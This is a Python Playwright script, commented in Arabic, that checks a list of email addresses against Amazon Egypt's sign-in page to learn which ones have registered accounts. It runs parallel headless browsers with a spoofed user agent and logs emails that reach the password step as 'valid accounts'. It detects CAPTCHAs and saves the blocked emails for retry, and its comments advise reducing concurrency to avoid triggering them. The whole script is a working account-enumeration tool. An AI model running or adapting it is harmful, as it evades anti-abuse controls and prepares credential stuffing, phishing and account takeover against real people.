import threading
import time
from concurrent.futures import ThreadPoolExecutor
from playwright.sync_api import sync_playwright

# عدد الجلسات المتزامنة (يمكنك تقليله إلى 2 أو 3 إذا لاحظت ظهور الكابتشا بكثرة)
MAX_WORKERS = 5
file_lock = threading.Lock()

def check_single_email(email: str, target_url: str, output_file: str, retry_file: str):
    with sync_playwright() as p:
        browser = p.chromium.launch(headless=True)
        context = browser.new_context(
            user_agent="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36"
        )
        page = context.new_page()

        # حظر الصور والملفات غير الضرورية لتسريع التحميل
        page.route(
            "**/*",
            lambda route: route.abort()
            if route.request.resource_type in ["image", "stylesheet", "font", "media", "other"]
            else route.continue_()
        )

        try:
            page.goto(target_url, wait_until="commit", timeout=6000)

            email_input = page.locator("input[type='email'], input[name='email']")
            email_input.wait_for(state="visible", timeout=4000)
            email_input.fill(email)

            # الضغط على Continue والانتظار حتى يكتمل تحميل الصفحة الجديدة
            page.locator("input[type='submit'], button[type='submit']").click()
            page.wait_for_load_state("domcontentloaded", timeout=7000)
            page.wait_for_timeout(350)

            current_url = page.url.lower()
            page_content = page.content().lower()

            # 1. العلامات المؤكدة لعدم وجود الحساب (صفحة إنشاء حساب جديد)
            is_not_registered = (
                "/ax/intent" in current_url
                or "/ap/register" in current_url
                or "looks like you're new to amazon" in page_content
                or "proceed to create an account" in page_content
                or "create your amazon account" in page_content
            )

            # 2. التأكد من عدم التعليق في نفس الصفحة الأولى
            still_on_email_step = (
                page.locator("input[name='email'][type='email']").is_visible()
                and page.locator("input[type='password']").count() == 0
            )

            # 3. اكتشاف ظهور اختبار التحقق البشري (CAPTCHA / Puzzle)
            is_captcha = (
                "captcha" in current_url
                or "opfcaptcha" in page_content
                or "puzzle" in page_content
                or "solve this puzzle" in page_content
            )

            # تصنيف النتيجة وحفظها في الملف المناسب
            if is_captcha:
                print(f"[CAPTCHA] Skipped (saved for retry): {email}")
                with file_lock:
                    with open(retry_file, "a", encoding="utf-8") as retry_out:
                        retry_out.write(email + "\n")
            elif not is_not_registered and not still_on_email_step:
                print(f"[VALID] {email}")
                with file_lock:
                    with open(output_file, "a", encoding="utf-8") as out:
                        out.write(email + "\n")

        except Exception:
            pass
        finally:
            context.close()
            browser.close()

def main():
    start_time = time.perf_counter()  # تسجيل وقت البداية بدقة عالية
    input_file = "emails.txt"
    output_file = "valid_accounts.txt"
    retry_file = "retry_emails.txt"
    login_url = "https://www.amazon.eg/-/en/ap/signin?openid.return_to=https%3A%2F%2Fwww.amazon.eg%2F&openid.identity=http%3A%2F%2Fspecs.openid.net%2Fauth%2F2.0%2Fidentifier_select&openid.assoc_handle=egflex&openid.mode=checkid_setup&openid.claimed_id=http%3A%2F%2Fspecs.openid.net%2Fauth%2F2.0%2Fidentifier_select&openid.ns=http%3A%2F%2Fspecs.openid.net%2Fauth%2F2.0"

    try:
        with open(input_file, "r", encoding="utf-8") as f:
            emails = [line.strip() for line in f if line.strip()]
    except FileNotFoundError:
        print(f"[ERROR] File '{input_file}' not found.")
        return

    if not emails:
        print("[INFO] 'emails.txt' is empty.")
        return

    print(f"[START] Fast-checking {len(emails)} accounts with {MAX_WORKERS} workers...\n")

    with ThreadPoolExecutor(max_workers=MAX_WORKERS) as executor:
        for email in emails:
            executor.submit(check_single_email, email, login_url, output_file, retry_file)

    elapsed_time = time.perf_counter() - start_time  # حساب الوقت المستغرق بالثواني
    print(f"\n[DONE] Finished in {elapsed_time:.2f} seconds!")
    print(f" -> Valid accounts saved in: '{output_file}'")
    print(f" -> Captcha-blocked accounts (if any) saved in: '{retry_file}'")

if __name__ == "__main__":
    main()